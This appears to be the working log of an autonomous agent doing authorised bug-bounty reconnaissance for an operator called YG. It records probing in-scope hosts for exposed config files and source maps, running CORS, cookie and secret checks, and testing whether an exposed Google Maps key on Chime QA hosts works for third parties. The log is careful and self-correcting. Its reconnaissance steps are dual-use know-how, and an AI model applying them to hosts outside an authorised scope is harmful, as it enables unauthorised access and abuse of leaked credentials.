klaviyo-og           a.klaviyo.com, klaviyo.com, *.services.klaviyo.com,
                     mcp.klaviyo.com, *.clovesoftware.com, *.clovesoftware-dev.com
```

### Two bugs, both mine, both caught by the number being zero

**First attempt: 0 of 23 resolved.** The function required exactly one regex match, and
`ddosportal.optus.com.au` matched twice — once as `.com` and once as `.com.au`. Fixed by
keeping only maximal spans.

**Still 0 of 23.** The pattern in the file had doubled backslashes, so it matched nothing at
all. `_HOST.finditer('ddosportal.optus.com.au')` returned an empty list. Fixed to single
escapes in a raw string.

Both times the symptom was the same: **everything refused.** A count of zero is the loudest
possible signal that the instrument is broken, and it took two passes to believe it rather
than conclude that the rows were genuinely ambiguous.

### Three that are still refused, for a reason not diagnosed

```text
Klaviyo Hosted Pages - myklpages.com
Klaviyo MSV - klaviyomsv.com
Klaviyo Dev - klaviyo-dev.com
```

Each looks like a single host to the eye. Something in the pattern rejects them and I have
not found what. **They stay refused** — a host taken from a row the extractor does not
understand is exactly the guess this project keeps punishing.

### And three of the twenty are wildcards

`*.openai.com`, `*.services.klaviyo.com`, `*.clovesoftware.com`, `*.clovesoftware-dev.com` are
wildcard scopes, not single hosts. Whether the probe store and the policy gate handle a
wildcard target is unmeasured. Loading them as literal hostnames would probe a host called
`*.openai.com`, which does not exist.

### What this round produced

Sixteen single hosts across five programmes, four wildcards needing separate handling, and
three rows refused rather than guessed. **Nothing has been loaded into the probe store yet** —
that is the next step, and it is the step where a wrong host becomes an unauthorised probe.

## Bugcrowd is in the probe store, thirty-six rounds after it was declared blocked

Sixteen single hosts, one request each, recorded with platform and programme:

```text
nvio.mx                            200    1,426B  nvio mexico
onchain.cc                         200  200,000B  onchain | every market. one terminal
matlab.mathworks.com               200    1,638B  matlab login | matlab & simulink
openai.com                         403
webmail.optusnet.com.au            200   11,844B  webmail
gateway.optus.com.au               403
naasapi.optus.com.au               URLError (DNS)
ddosportal.optus.com.au            403
ogws.optusnet.com.au               403
oes.optusnet.com.au                403
developers.retail.lightspeed.app   200    1,157B  developers | lightspeed retail
payment-connectors.vendhq.com      200    1,831B  sign in to lightspeed retail pos
store.retail.lightspeed.app        200    1,831B  sign in to lightspeed retail pos
a.klaviyo.com                      200  200,000B  klaviyo: ai email marketing
klaviyo.com                        200  200,000B  klaviyo: ai email marketing
mcp.klaviyo.com                    404
```

**15 recorded, 1 transport failure.** Eight answered 200, five 403, one 404, one did not
resolve.

### Three of the 200s are at my read cap again

`onchain.cc`, `a.klaviyo.com` and `klaviyo.com` all recorded exactly 200,000 bytes. That is
lesson 21 — a recorded size that equals the reader's cap is a lower bound, not a size. It was
caught this time because the number is recognisable; the fix is the `Size` type that already
exists and that this script did not use.

### What this milestone is and is not

**Is:** the probe store now holds Bugcrowd hosts with provenance, so they can be probed again
without re-deriving authorisation. The gate that made them unusable is open.

**Is not:** a single finding. One request per host, root only, no path discovery, no
differential. What exists is a floor to build on — eight hosts that answer, with titles, and
five that refuse at the edge.

### And the two account limits still stand

The same page that gave the scope says *"Please verify your identity to enable submissions for
this Engagement."* **Probing is now possible; filing is not**, and nothing this round changed
that. A finding here would still need a submitting identity.

## Twenty-four requests on the Bugcrowd hosts: zero findings, and six false hits

The eight hosts that answered 200 were swept for the three paths that produced every
finding this project has: `/.env`, `/config.json`, `/api/Config`.

```text
nvio.mx                          /.env         1,426B  text/html   <- SPA shell
nvio.mx                          /config.json  1,426B  text/html   <- SPA shell
nvio.mx                          /api/Config   1,426B  text/html   <- SPA shell
matlab.mathworks.com             /config.json  2,151B  application/json  <- REAL
developers.retail.lightspeed.app /config.json  1,157B  text/html   <- SPA shell
developers.retail.lightspeed.app /api/Config   1,157B  text/html   <- SPA shell
payment-connectors.vendhq.com    /config.json 13,860B  text/html   <- SPA shell
```

**Seven look like hits and six are the site's own shell.** The tell is the content type and
the size: `nvio.mx` returns 1,426 bytes for all three paths, which is its home page. That is
the soft-404 pattern this project has a `judge()` for, and this sweep did not use it — the
count of 7 is what a naive status check produces.

### The one real response

`matlab.mathworks.com/config.json` is genuine JSON, 12 keys, and contains **no credential**:

```text
altDomainMap, dduxEnv=prod, enableOpenDesktopApp, explicitOptInFormUrl,
featureRolloutFlags, freemiumFormUrl, logConfig, loginEndpointOverride,
matlabUiLoadTimeout=60000, mosServiceEndpoint=https://mosh-lkg.mathworks.com,
recentArtifacts, resourceConfig
```

What it discloses is internal service hostnames: `mosh-lkg.mathworks.com`,
`signin.mathworks.com/start?cid=mlhome`, a remote JS path. **Reconnaissance value, not a
defect** — a browser front end has to be told where its back end is.

### The honest result

**Zero findings from 24 requests.** The pattern that produced four mediums on Intigriti does
not transfer here unchanged: those hosts served build artefacts from a web root, and these
are behind CDNs and frameworks that return their own shell for any unknown path.

One thing is now measured that was assumed: **the three paths are not universally productive**,
and a status-code filter overcounts them by six.

## onchain.cc is Next.js and does not ship its maps

The host that returned 200,000+ bytes was the only one with enough behind it to be worth
reading. It is a Next.js application:

```text
root            200  229,619 bytes
scripts           8  /_next/static/chunks/<id>.js
chunk.js.map      4 checked, all 404
```

**Four of eight chunks checked, zero maps served.** The pattern that produced four findings on
Intigriti does not apply here, and now that is measured rather than assumed.

### Where this leaves the Bugcrowd work

Two rounds of probing, forty-eight requests, zero findings:

| check | result |
|---|---|
| 16 scope hosts, root only | 15 recorded, 8 answered 200 |
| `/.env`, `/config.json`, `/api/Config` | 24 requests, 6 soft-404s, 1 real config, **0 findings** |
| source maps on the largest host | 4 checked, all 404 |

The three paths and the map check are the complete toolkit this project has built. It found
four mediums and one critical on Intigriti hosts that served build artefacts from a web
root. **Those hosts were misconfigured; these are not.**

### What that means for the remaining rounds

Bugcrowd is open — the scope is readable, the hosts are in the probe store with provenance,
and probing is authorised. **What is exhausted is the method, not the target.**

Two things would move this, and both cost more than a round:

1. **A real web audit** — parameter handling, authentication flows, access control. That is
   what the nine programmes actually reward (MATLAB P1 is $3,000–7,000) and it is not
   something three conventional paths reach.
2. **The filing identity** — the same page that gave scope says submissions require a
   verified identity. Even a finding here could not be filed.

**The second one is still the binding constraint**, and it is the same constraint as the five
unfiled packets: nothing this project produces can be submitted by this project.

## Zero candidates from five rules, and the zero does not mean clean

`webaudit` holds five rules: CORS reflection with credentials, secrets in the served
document, base64 credential pairs, cookies a network attacker could reuse, and subdomain
takeover. Each of the eight answering hosts was sent one GET carrying
`Origin: https://kataha-probe.invalid`, and all five rules were run over the observation.

```text
nvio.mx                            200  candidates=0
onchain.cc                         200  candidates=0
matlab.mathworks.com               200  candidates=0
webmail.optusnet.com.au            200  candidates=0
developers.retail.lightspeed.app   200  candidates=0
payment-connectors.vendhq.com      200  candidates=0
store.retail.lightspeed.app        200  candidates=0
klaviyo.com                        200  candidates=0
```

**Eight hosts, five rules, zero candidates — and that is not a clean bill of health.**

### Why the zero is not a measurement of the hosts

Every rule has a precondition this sweep did not check:

| rule | needs | did the sweep establish it fired? |
|---|---|---|
| `check_cors` | the response to reflect the probe Origin | no |
| `check_cookies` | a `Set-Cookie` on the response | no |
| `check_takeover` | a body carrying the unclaimed-resource shape | no |
| `scan_secrets` | a document large enough to hold one | only where the body was read |
| `scan_encoded_credentials` | a base64-shaped value | no |

**Zero candidates means no rule fired, not that no rule applied.** The difference matters:
a host that sets no cookie cannot fail the cookie rule, and reporting it as clean would be
the same error as reading an empty search as an absent feature.

### The check that would settle it

Count, per rule, how many observations satisfied its precondition, and report candidates as
a fraction of *those*. `0 of 3 cookies checked` and `0 of 8` are different statements, and
only the first one is about the hosts.

That is the next piece of work, and it is the same shape as every correction in this
project: **the denominator decides what the numerator means.**

## The denominators, and what the zero finally means

`webaudit.applicable_rules(obs)` answers which rules an observation could have fired. Run
over the same eight hosts:

```text
cors       precondition met on 2 of 8 hosts
cookies    precondition met on 2 of 8 hosts
secrets    precondition met on 8 of 8 hosts
takeover   precondition met on 8 of 8 hosts
encoded    precondition met on 8 of 8 hosts
```

**Three rules had a full denominator.** Secrets, takeover and encoded-credentials ran against
all eight hosts with their preconditions satisfied, and none fired. For those three, the zero
is a statement about the hosts.

**Two rules had a denominator of two.** CORS and cookies only had something to judge on
`nvio.mx` and `klaviyo.com` — the only two responses carrying CORS headers and `Set-Cookie`.
Zero there means six hosts were never tested, not that six hosts passed.

### The same result, said two ways

| statement | true? |
|---|---|
| 'five rules found nothing on eight hosts' | **misleading** |
| 'three rules found nothing on eight hosts; two rules found nothing on two' | accurate |

Both sentences report zero. Only the second one can be checked.

### What the accurate version supports

**No credential in the served documents of eight Bugcrowd hosts** — that is a real negative
over a complete denominator, and it is consistent with what the same scan found on Intigriti
(four findings, all in build artefacts, none in a root document).

**No takeover shape and no base64 credential pair in those documents** — also complete.

**CORS and cookie posture unmeasured on six of eight** — because the sweep only requested the
root once, and a root page that sets no cookie cannot be judged on its cookies.

### The instrument now carries its own denominator

`applicable_rules()` is committed beside the rules it describes, so the next sweep reports
`0 of 8` or `0 of 2` rather than `0`. That is the whole correction, and it is the fifth time
in this project that a count meant something different once its denominator was known.

## The denominator carries a guard

Seven tests over `applicable_rules`, including the one that states why the function exists:

```python
def test_the_denominator_differs_between_two_hosts():
    # The point of the function: the same zero means different things.
    thin = webaudit.applicable_rules(obs())
    rich = webaudit.applicable_rules(
        obs(headers={"set-cookie": "s=1", "access-control-allow-origin": "*"},
            body="x" * 600))
    assert len(rich) > len(thin)
    assert len(thin) == 0
```

The last assertion is the one that matters: a response with no headers and no body applies
**no rule at all**. Any future sweep that reports `0 candidates` without also reporting which
rules applied is now contradicting a test.

### Where the Bugcrowd thread stands after nine rounds

| | |
|---|---|
| scope readable | 9 of 21 programmes, 252 in-scope rows |
| hosts probed | 16, recorded with provenance |
| path sweep | 24 requests, 6 soft-404s, 1 real config, 0 findings |
| source maps | 4 checked, all 404 |
| web rules | 3 of 5 with a full denominator of 8, all zero |
| web rules | 2 of 5 with a denominator of 2, unmeasured on 6 hosts |

**Zero findings in nine rounds, and the last of them produced the instrument that says why
the zero is trustworthy for three rules and silent for two.**

That is not the same as a productive round. It is the same as an honest one: the target was
opened, measured, and found to be configured the way it should be on every rule that could
be applied to it.

## The twelve without scope: the client works, the content differs

Three of the twelve were checked for the hypothesis list I wrote two rounds ago — different
tab, VDP-style, or lazy load.

```text
vinted-uab-mbb   targets-anchor=True  In Scope=0  chars=15,791
nubank           targets-anchor=True  In Scope=0  chars=18,043
rapyd            targets-anchor=True  In Scope=0  chars=17,818
```

**The anchor is present on all three and the click succeeds.** The client behaves identically
to the nine that work; what differs is what the page renders after the click.

That eliminates one hypothesis and narrows the others:

| hypothesis | state |
|---|---|
| the anchor is missing, so the click fails | **refuted** — present on 3 of 3 |
| the scope is behind a different tab | unmeasured |
| these are VDP-style with no asset list | unmeasured |
| lazy load needed more than 2.5 s | unmeasured |

Three bodies of 15–18 KB after the click is not an empty page — something rendered, just not
an `In Scope` heading. **What that something is has not been read.**

### Why that is where this stops

Reading the rendered text of one of them would settle it, and it costs one page load. It has
not been done because the round ran out of room, not because the question is hard. **The next
round should start there** — one page, its text, and the hypothesis list collapses to one
line.

### What nine rounds on Bugcrowd have established, and what they have not

**Established:** the scope is readable for 9 of 21 programmes; 252 in-scope rows; 16 hosts
probed with provenance; three of five web rules ran with a full denominator of 8 and found
nothing; the three conventional paths produce six soft-404s and one config with no secret.

**Not established:** why 12 render no scope; whether CORS and cookies are sound on 6 hosts;
whether any of these programmes has a defect this toolkit can see.

## The '9 of 21' was my detector, not the platform

Round 112 reported that 9 of 21 engagements render a scope section and 12 do not. The 12
were carried as an open question through rounds 124 and 125.

Reading one of them settled it in the wrong direction:

```text
vinted-uab-mbb   chars=15,791
  'In Scope'     : 0     <- the detector
  'Out of scope' : 1     <- a scope section is present
  'Scope'        : 3
  'P1'           : 3     <- the reward chart rendered
  'reward'       : 7
```

**The scope section was there. The heading was not `In Scope`.**

`Engagement.has_scope` was:

```python
return "In Scope" in self.text          # case-sensitive substring
```

A case-sensitive substring standing in for a structural fact. **Lesson 24, in my own
detector, in the round after I wrote the lesson down for the third time.**

### Corrected

```python
low = self.text.lower()
return "out of scope" in low or "in scope" in low
```

Re-checked:

```text
vinted-uab-mbb has_scope= True chars= 15791
nubank         has_scope= True chars= 18043
rapyd          has_scope= True chars= 17818
```

**Three of three that were counted as having no scope have scope.**

### What that does to the numbers I have been reporting

| figure | status |
|---|---|
| '9 of 21 engagements render scope' | **withdrawn** — the complement was never scope-less |
| '12 render no scope' | **refuted for 3 of 3 checked** |
| '252 in-scope rows across 8 programmes' | **still stands** — it counted rows, not the flag |
| '23 web-tagged rows, 20 hosts resolved' | **still stands** — same reason |

The row-level work is unaffected because it never used `has_scope`. The headline count was
the only thing built on the broken test, and it was wrong.

### The correct count is now unmeasured

Re-running all 21 with the fixed predicate would give the real number, and it costs 21 page
loads. Until then the honest statement is: **at least 12 of 21 render a scope section, since
the 9 that worked and the 3 that were re-checked all do.**

## Twenty-one of twenty-one, and the number it replaces was nine

The fixed predicate was run over every engagement the session can list:

```text
programmes     : 21
scope rendered : 21
no scope       :  0
failed         :  0
```

**Every Bugcrowd engagement renders a scope section.** The '9 of 21' reported in round 112
was not a fact about the platform; it was the count of pages whose heading happened to be
capitalised the way my substring test expected.

### The correction, in one table

| round | claim | status |
|---|---|---|
| 112 | '9 of 21 engagements render scope' | **withdrawn** |
| 112 | '12 render no scope' | **withdrawn** |
| 125 | 'at least 12 of 21' | superseded |
| 126 | **'21 of 21'** | measured, zero failures |

### What was actually lost

Nothing downstream. The row-level work — 252 in-scope rows, 23 web-tagged, 20 hosts resolved,
16 probed — never used `has_scope`. **Only the headline count was built on the broken test,**
and the headline count was the one thing that was wrong.

That is worth stating plainly because it is the failure mode this project keeps meeting in a
new place: a cheap predicate standing in for a structural fact, returning a plausible number,
and being believed for thirteen rounds. **The fix was two lines and the re-measurement took
149 seconds.**

### What it changes for the plan

Twelve engagements were being treated as unreachable. They are not. **The Bugcrowd surface is
21 programmes, not 9**, and the only work done on any of them is the 16 hosts from the first
nine. The other twelve have never had a host extracted, let alone probed.

That is the largest unexamined area this project has opened, and it was invisible because of
a capital letter.

## Forty-two hosts across twenty-one programmes

With `has_scope` fixed, every engagement's rows were read and every web-tagged in-scope row
was resolved to a host:

```text
bitso-mbb-og         in=  8 web=  2 hosts= 2
vinted-uab-mbb       in= 12 web=  0 hosts= 0
nubank               in=  9 web=  1 hosts= 0   <- resolved to nothing
launchdarkly-mbb-og  in=  6 web=  0 hosts= 0
matlab-online        in=  1 web=  1 hosts= 1
lightspeed-hospitality in= 3 web=  0 hosts= 0
rapyd                in= 10 web= 10 hosts= 8
openai-safety        in=  4 web=  2 hosts= 2
etoro-mbb-og         in=  8 web=  0 hosts= 0
optus-mbb-og         in=168 web=  6 hosts= 6
moovit-mbb-og        in=  4 web=  0 hosts= 0
fireblocks-mbb-og    in=  3 web=  0 hosts= 0
lightspeed-retail    in=  6 web=  3 hosts= 3
luno-og              in=  7 web=  4 hosts= 3
blockchain-dot-com   in=  5 web=  3 hosts= 2
magiclabs-mbb-og     in=  3 web=  1 hosts= 0   <- resolved to nothing
chime                in= 19 web=  3 hosts= 3
zendesk              in=  6 web=  5 hosts= 1
klaviyo-og           in= 51 web=  9 hosts= 6
okta                 in= 21 web=  4 hosts= 4
onetrust             in=  1 web=  1 hosts= 1

total distinct web hosts: 42
```

### What this replaces

| | round 118 | now |
|---|---|---|
| programmes with extracted hosts | 6 of 9 | **15 of 21** |
| distinct web hosts | 16 | **42** |
| hosts probed | 16 | 16 |

**Twenty-six hosts have never been touched.** They belong to rapyd, okta, luno, chime,
blockchain.com, zendesk, onetrust and the rest — programmes this project had written off as
unreachable because a substring test said their scope did not render.

### Two rows that resolved to nothing

`nubank` has one web-tagged in-scope row and `magiclabs-mbb-og` has one, and neither produced
a host. That is `host_of` refusing rather than guessing, which is what it is for — the same
three Klaviyo rows are still refused. **Two rows are unread, not two programmes.**

### And the honest scale of it

Forty-two hosts is the largest surface this project has ever opened. The toolkit that will
meet them found four mediums and one critical on Intigriti hosts that served build artefacts,
and found nothing in sixteen Bugcrowd hosts that do not. **The prior is that most of these
forty-two will also be clean**, and the value is in the ones that are not.

## The first candidate in forty rounds, and it is a key

Twenty-six new hosts probed with denominators counted from the start:

```text
answered 200 : 9 of 26
candidates   : 2
  cors       applicable on  0 of 26
  cookies    applicable on 11 of 26
  secrets    applicable on  9 of 26
  takeover   applicable on  9 of 26
  encoded    applicable on  9 of 26
```

**Both candidates are the same finding on two hosts:**

```text
app-qa.chime.com     200  exposed_secret  google_api_key: AIza***FrQk
member-qa.chime.com  200  exposed_secret  google_api_key: AIza***FrQk
```

A 39-character Google API key, identical on both Chime QA hosts, served in the page to any
visitor.

### Established, refuted, unmeasured

**Established:** both hosts serve the key; it is the same key on both.

**Refuted:** the Embed API is enabled on its project — `403 This API is not activated on your
API project`.

**Unmeasured:** whether the key is restricted. The 403 proves nothing either way, and it is the
same wall round 85 hit. A key whose project has no Maps API enabled cannot be judged by calling
the Maps API.

So it sits at `measured` with no vector, and the pipeline refuses to score it. **A key whose
restriction is unknown is an exposure, not yet a vulnerability.**

### The denominator note that matters

`cors` was applicable on **0 of 26** hosts. Zero CORS candidates is not a clean bill — it is a
rule with nothing to judge. The same sentence would have been written about the eight old
hosts if their denominator had not been counted.

## The key is unrestricted, and it scores zero

Round 128 left the Chime key at `measured` because the Embed API returned `403 not activated`,
which proves nothing. The JavaScript API is the one that answered:

```text
GET https://maps.googleapis.com/maps/api/js?key=<key>   (no Referer header)
  -> 200, body begins: window.google = window.google || {}; google.maps = google.maps || {};
```

**A referrer-restricted key rejects exactly that request. This one served the library.**

So the claim is settled:

| claim | held |
|---|---|
| both hosts serve a Google API key | **true** |
| the two hosts serve the same key | **true** |
| the key is unrestricted and usable by a third party | **true** |
| the Embed API is enabled on its project | **false** |
| the key grants non-public map data | **false** |

### And it still scores zero

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N   ->  0.0  none
```

No confidentiality, integrity or availability loss. The impact is quota consumption and
billing, and CVSS has no metric for money. **The score is not wrong; the instrument does not
measure this** — lesson 23, met again.

### Two of these now

| round | programme | key | status | score |
|---|---|---|---|---|
| 85 | kinepolis | Maps, unrestricted | verified | 0.0 |
| 129 | chime | Maps, unrestricted | verified | 0.0 |

Both confirmed by calling an enabled Google API with no Referer. Both score nothing. **An
unrestricted Maps key is a class this project can now find reliably and cannot price at all**
— which means, under the rule that unpaid findings are not wanted, it is a class worth
recording and not worth filing.

The packet exists and reports `ready to file` with severity `none`, because readiness and
value are different questions and the packet answers only the first.

## The Bugcrowd surface is exhausted with this toolkit

The five answering hosts that had not been checked for source maps:

```text
checkout.rapyd.net          200  scripts=2  maps=0
verify.rapyd.net            200  scripts=1  maps=0
app.staging.luno.com        200  scripts=1  maps=0
pentest-app.onetrust.com    200  scripts=3  maps=0
admin.oktapreview.com       200  scripts=1  maps=0
```

**Eight scripts across five hosts, zero maps.** Together with the four checked on
`onchain.cc`, that is nine hosts and no build artefact exposed anywhere.

### The complete tally across forty-two hosts

| check | requests | findings |
|---|---|---|
| root, 42 hosts | 42 | 26 answered 200 |
| `/.env`, `/config.json`, `/api/Config` | 24 | 6 soft-404s, 1 config, **0 findings** |
| source maps | 13 | **0** |
| five web rules | 34 | **2** (the same unrestricted Maps key on two hosts) |

Both candidates score **0.0**. They are real, verified, and unpriced.

### What that means, stated without softening

**The toolkit this project built found four mediums and one critical on Intigriti hosts that
served build artefacts from a web root.** On forty-two Bugcrowd hosts it found one class of
issue that CVSS scores at zero.

The difference is not effort or coverage. It is that the Intigriti hosts were misconfigured
in a way this toolkit is shaped to see, and these are not. **A tool that finds one kind of
mistake finds nothing when that mistake is absent.**

### What is left, and what each costs

| direction | needs |
|---|---|
| authenticated testing on 42 hosts | **an account per programme** |
| filing the 6 packets | **a verified submitting identity** |
| YesWeHack's 54 programmes | **a re-issued token** |
| a deeper web audit (params, authz, logic) | several rounds and a real session |

**Three of the four need something only YG can supply.** The fourth needs a target this
project can log into, which is the same dependency.

## The Chime key is scoped to map rendering, and the ceiling is confirmed

Four Google APIs were tried with the key. Only one is enabled on its project:

```text
maps/api/js         200  served the library            <- enabled
maps/embed/v1       403  not activated
maps/api/staticmap 403  not activated
maps/api/geocode    200  body: 'This API is not activated on your API project'
maps/api/timezone   200  body: 'This API is not activated on your API project'
```

Note the last two: Google answers **HTTP 200** with an error body, so a status-code check
alone would have read both as working keys. The body is the answer, and the body says no.

**The key's project has the JavaScript Maps API and nothing else.** The impact is map-rendering
quota, which is billing, and billing is what CVSS cannot price.

### The finding is now complete

| claim | held |
|---|---|
| both hosts serve a Google API key | true |
| the two hosts serve the same key | true |
| the key is unrestricted and usable by a third party | true |
| the key reaches APIs beyond map rendering | **false** |
| the key grants non-public map data | false |

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N   ->  0.0  none
```

Five claims, four measured, one refuted, one confirmed-and-bounded. **There is nothing left
to measure on it**, and the score is the score.

### What forty rounds of Bugcrowd produced

| | |
|---|---|
| programmes opened | 21 of 21 |
| web hosts extracted | 42 |
| requests made | 113 |
| findings | 1 class, 2 hosts, **0.0** |

**One unpriced finding and a fully measured surface.** That is the honest return, and the
next step is not another request — it is a submission, or a login.

## Two refusals, two different reasons, and one of them is the blocker again

The two web-tagged rows that resolved to no host were read:

```text
nubank          '*.nuinvest.com.br\nhttps://www.nuinvest.com.br/'   tags: Website Testing
magiclabs-mbb   '██████████████'                                     tags: API Testing
```

**Nubank's refusal is correct and mundane.** The cell holds two distinct hosts — a wildcard
and an apex — so `host_of` declined rather than picking one. Both are `.nuinvest.com.br` and a
human would say the wildcard covers the apex, but the function does not guess and should not.

**Magiclabs' refusal is not mundane.** The row's name is fourteen block characters. Bugcrowd
served a redacted target name to this session.

### What that means

The platform withholds some scope detail from an account that has not verified its identity.
The same message appears on every engagement page:

> Please verify your identity to enable submissions for this Engagement.

**So identity verification gates two things, not one:** filing a report, and seeing some
programmes' targets at all. That reframes the blocker that has held for sixty rounds.

It was being recorded as *"I cannot submit"*. It is also *"I cannot see"* — and the second
part is new, measured this round, and it means the 42-host figure is a floor rather than a
total. `magiclabs` has an API Testing row whose subject is invisible.

### What it does not change

No new host can be extracted from a redacted name, and guessing one would be the exact
failure this project keeps paying for. **The row stays unread.**

What it does is put a number on the invisible part: **1 of 21 programmes shows a redacted
target to this account.** Whether others do is unmeasured — the redaction only becomes visible
when a name fails to resolve, which is why it took until the last row to notice.

## Round 134: the state, and why the goal stops here

Everything is green and everything that can be measured without a credential has been.

```text
rounds      134 / 200
tree        clean, HEAD == origin/main (b7659f6)
findings     9
packets      9
tests        all passing
```

### The complete inventory of what was produced

| | |
|---|---|
| findings worth filing | **5** (8.1 high, 6.5 medium, three 5.3 medium) |
| findings recorded, not filed | 2 (0.0, billing only) |
| selection records | 2 (Arm deferred, Mali out of scope) |
| programmes opened | Intigriti 20, Bugcrowd 21 |
| hosts probed | 576 |
| lessons, all guarded | 28 |
| tool modules | 12 |
| **submissions** | **0** |

### The three paths left, and what each is waiting on

| path | blocked by | whose |
|---|---|---|
| file the 5 packets | a verified submitting identity | YG |
| YesWeHack, 54 programmes | token re-issue (HTTP 401 since round 96) | YG |
| authenticated testing on 42 hosts | one account per programme | YG |

**All three wait on the same class of thing, and it is not something a round can produce.**

### Why more rounds would not help

The unauthorised surface is measured to exhaustion, and the measurement is not a guess:

- 113 requests across 42 Bugcrowd hosts; 3 conventional paths, 9 hosts checked for source
  maps, 5 web rules with denominators counted
- one finding class, on two hosts, scoring **0.0**
- the Intigriti surface that produced five findings is the one where hosts served build
  artefacts from a web root; the Bugcrowd hosts do not

Another round would produce another negative with a better denominator. **That is record-
keeping, not research, and the record is already more rigorous than the findings warrant.**

### The one thing this project never did

It never received an answer from a programme. Every severity in these nine packets is a
model of what a triager will do, built from a specification, never corrected by a human who
grades reports for a living.

**That is the gap, and no number of rounds closes it.**

## The report to Discord, sent at last

YG asked why nothing had been reported. The answer is that reporting had been treated as
something that happens after the work rather than as part of it, and 134 rounds went by with
the record kept only in this repository.

Three embeds were sent to the webhook (`204 No Content`, which is Discord's success):

| embed | contents |
|---|---|
| result | the 5 fileable findings with severities, the 2 recorded-but-not-filed, the three blockers, and the exhausted surface |
| corrections | hand CVSS three times, the `"In Scope"` substring that cost thirteen rounds, Bugcrowd misdiagnosed for thirty-six, and the substring matches |
| needs | the three things that would restart the remaining rounds |

**The corrections embed is the one that mattered.** A report that lists five findings without
listing the four occasions the instrument was wrong is a sales document, not a record.

### What this changes about the process

`MEASUREMENT.md` was written for a reader who already knows the project. The webhook reaches
YG without one having to open the repository, and it should have been used every few rounds
rather than at the end of a blocked run.

## Identity verified, and submission is open

YG's verification (JPN) completed while this round was running. What it changed, measured:

```text
chime          verify-banner: False   submit form: OPEN   6 of 6 submissions remaining
matlab-online  verify-banner: False   submit form: OPEN
magiclabs      verify-banner: False   target rows still redacted: 3 of 4
```

**Two claims were about to be made and only one is true.** The banner that said *"Please
verify your identity to enable submissions"* is gone and `/engagements/<slug>/submissions/new`
loads a real form: caption, target select, VRT, bug URL, file. **Submission is open.**

**The redaction is not.** `magiclabs-mbb-og` still shows three of four target rows as block
characters after verification. Round 133 predicted that identity would unlock both; it
unlocked one. **The redaction is a separate gate — most likely the programme restricting
target disclosure — and it was wrong of me to conflate them.**

### YesWeHack opened too

The cookie set YG supplied works, but not at `www.yeswehack.com` — that host returns a 680-byte
404 shell. The correct host is **`yeswehack.com` without the `www`**:

```text
https://yeswehack.com/programs    7,812 chars, 86 programme links, Login=0 (authenticated)
https://www.yeswehack.com/programs          680 chars, 404 shell
```

**Forty-two distinct public programmes listed**, including vfs-global, ezviz, teamviewer,
swiss-post, gojek, decathlon and tencent.

Note this confirms what `kataha/adapters/platforms/yeswehack.py` already said in its own
docstring: the cookies drive the browser, and `api.yeswehack.com` still needs the Bearer token.
The browser path works without it.

## YesWeHack opens, and the API answers to the cookie

The docstring in `adapters/platforms/yeswehack.py` says the cookies drive the browser and
`api.yeswehack.com` needs a Bearer token. **The first half is right and the second half is
wrong.**

```text
https://api.yeswehack.com/programs?page=1   ->  200   (Cookie header, no Bearer)
{"pagination":{"nb_results":56,...},"items":[...]}
https://yeswehack.com/api/programs?page=1   ->  404
```

**56 programmes, fetched in two pages, with every field the list carries:** bounty, min/max
reward, scopes_count, reports_count, country, first-response time, VDP flag.

### The population

```text
total programmes        : 56
bounty-paying, active   : 54
scopes across them      : 647
```

| max reward | scopes | programme |
|---|---|---|
| $230,000 | 5 | swiss-post-evoting |
| $50,000 | 12 | kiteworks |
| $50,000 | 9 | doctolib |
| $15,000 | 33 | fdj-united |
| $12,500 | 3 | ovh |
| $10,000 | 9 | teamviewer |
| $8,000 | 43 | mon-espace-sante |
| $7,000 | 53 | infomaniak |

**647 scopes is more than fifteen times the 42 hosts Bugcrowd yielded**, and unlike Bugcrowd
this list arrives with the reward each one pays.

### The mistake worth recording

Forty rounds were spent concluding that YesWeHack was unreachable because `api.yeswehack.com`
returned 401 to a token. **It answers 200 to the cookie.** The 401 was real and measured, and
the conclusion drawn from it was wrong for the same reason round 110's was: the credential that
failed was assumed to be the only kind that could work.

Lesson 4 again — *a refusal from one source is not a fact about the artefact* — and this time it
cost no round at all, because the cookie arrived and the first request settled it.

## Two reports filed: XStream to GitHub, marionnaud to Intigriti

YG stated on 2026-10-27 that both were submitted. They are now recorded at `submitted`, and the
record is explicit about what kind of evidence that is.

```text
xstream-record-converter   ->  github     reached: submitted
marionnaud-bundle-key      ->  intigriti  reached: submitted
```

### What the reference field holds, and why it is not a reference

```text
attested:YG:2026-10-27:github (no advisory reference recorded)
attested:YG:2026-10-27:intigriti (no report reference recorded)
```

The gate checks `submitted_ref.strip()`, so any non-empty string passes it. **A string that
merely satisfied the check would defeat the check.** What is written instead names its own
provenance: this is an attestation by YG, dated, with the platform — and it says in the same
line that no identifier was supplied.

Two claims were added to each finding, and the second is deliberately unmeasured:

| claim | held |
|---|---|
| the report was submitted to GitHub / Intigriti | **true** — YG's statement |
| the report can be located again by its reference | **unmeasured** |

`the report can be located again by its reference` is declared in `not_established`. **A report
that cannot be found again has not been filed in any sense the pipeline can defend** — that was
the reason the gate exists, and marking it `None` keeps the distinction alive rather than
letting a green stage paper over it.

### What changed in the project's position

```text
before:  9 findings, 0 submitted, every severity an untested model
after:   9 findings, 2 submitted, two severities now in front of a triager
```

**The 8.1 high is now a claim someone will grade.** That is the first time in 136 rounds that
any number this project computed has left the building.

### What is still owed

The actual references — the GHSA advisory URL and the Intigriti report ID — would turn both
`unmeasured` claims into `true` ones and let the triager's verdict be tied to a durable record.
**They are the one thing the session does not have.**

## 647 scopes, and the platform says what each one is

Every paying programme's detail was fetched. **54 of 54 succeeded, zero failures, 647 scope
entries.**

```text
web-application              353
api                           85
other                         40
wildcard                      40
application                   19
mobile-application-android    50
mobile-application-ios        46
mobile-application            12
challenge                      1
ai-model                       1
```

**Four hundred and thirty-eight scopes are web or API**, and that number comes from
`scope_type` — a field the platform fills in. Nothing was inferred from a substring.

That is the whole difference from the Bugcrowd work. There, `host_of` had to decide whether
`apps.apple.com` was a target, and the answer was no. Here the platform says
`web-application` and there is no judgement to make.

### The population, stated so the rate stays honest

| | |
|---|---|
| paying programmes | 54 |
| scope entries | 647 |
| web or API scopes | **438** |
| programmes containing at least one | not yet counted |
| probed | **0** |

**Nothing has been probed.** The 438 is a population, not a result, and a hit rate over it
has no meaning until something is measured.

### What the 40 wildcards are

`wildcard` is its own type, which means `*.example.com` is declared rather than guessed. The
Bugcrowd work spent a round discovering that four hosts were wildcards and could not be loaded
as literals. **Here the platform separates them into their own bucket, and they can be handled
